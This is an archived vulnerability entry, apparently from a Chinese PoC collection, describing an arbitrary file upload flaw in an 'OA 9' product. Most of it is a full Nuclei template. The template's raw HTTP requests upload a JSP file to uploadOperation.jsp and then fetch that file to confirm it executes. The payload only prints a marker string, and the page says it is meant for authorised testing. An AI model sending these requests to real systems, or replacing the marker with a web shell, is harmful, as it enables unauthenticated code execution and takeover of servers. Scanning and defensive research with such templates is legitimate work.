---
title: 'oa-v9-uploads-file: OA 9 - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OA 9
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/oa-v9-uploads-file.yaml
biupoc_url: https://poc.biu.life/ti/NHVAf7PaP47kz_2KOS4ERdao7nNAjQ8rBpScJ_4sLbognaBfWJBtp7HwlWlkWHpN1pqgDWLjlLaZ3-APPZ6C-2nNhF0
references:
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/high/oa-v9-uploads-file.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://blog.51cto.com/u_12364708/11337568
- https://www.ddosi.org/one-fox-v5/
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
---

# oa-v9-uploads-file: OA 9 - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NHVAf7PaP47kz_2KOS4ERdao7nNAjQ8rBpScJ_4sLbognaBfWJBtp7HwlWlkWHpN1pqgDWLjlLaZ3-APPZ6C-2nNhF0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OA 9
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OA 9 is susceptible to arbitrary file upload via the uploadOperation.jsp endpoint. These files can be subsequently called and are executed by the remote software, and an attacker can obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: oa-v9-uploads-file

info:
  name: OA 9 - Arbitrary File Upload
  author: pikpikcu
  severity: high
  description: OA 9 is susceptible to arbitrary file upload via the uploadOperation.jsp endpoint. These files can be subsequently called and are executed by the remote software, and an attacker can obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://mp.weixin.qq.com/s/wH5luLISE_G381W2ssv93g
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 8.8
    cwe-id: CWE-94,CWE-434
  metadata:
    max-request: 2
  tags: rce,jsp,fileupload,intrusive,vuln

http:
  - raw:
      - |
        POST /page/exportImport/uploadOperation.jsp HTTP/1.1
        Host: {{Hostname}}
        Origin: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFy3iNVBftjP6IOwo

        ------WebKitFormBoundaryFy3iNVBftjP6IOwo
        Content-Disposition: form-data; name="file"; filename="poc.jsp"
        Content-Type: application/octet-stream

        <%out.print(2be8e556fee1a876f10fa086979b8c7c);%>
        ------WebKitFormBoundaryFy3iNVBftjP6IOwo--
      - |
        GET /page/exportImport/fileTransfer/poc.jsp HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2, "2be8e556fee1a876f10fa086979b8c7c")'
          - 'status_code_2 == 200'
        condition: and
# digest: 4a0a0047304502201c1cdf32f1bb754ed06274ee58376d029fba959308cade36680b5983d754505d022100d3ba0f19509088655f79021cc3aa61119aaaf0988b5b7b14d86afcc61f5eebbb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_oa-v9-uploads-file-oa-9-arbitrary-file-upload.yaml`](../../pocs/2025/2025_oa-v9-uploads-file-oa-9-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/oa-v9-uploads-file.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/high/oa-v9-uploads-file.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://blog.51cto.com/u_12364708/11337568
- https://www.ddosi.org/one-fox-v5/
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
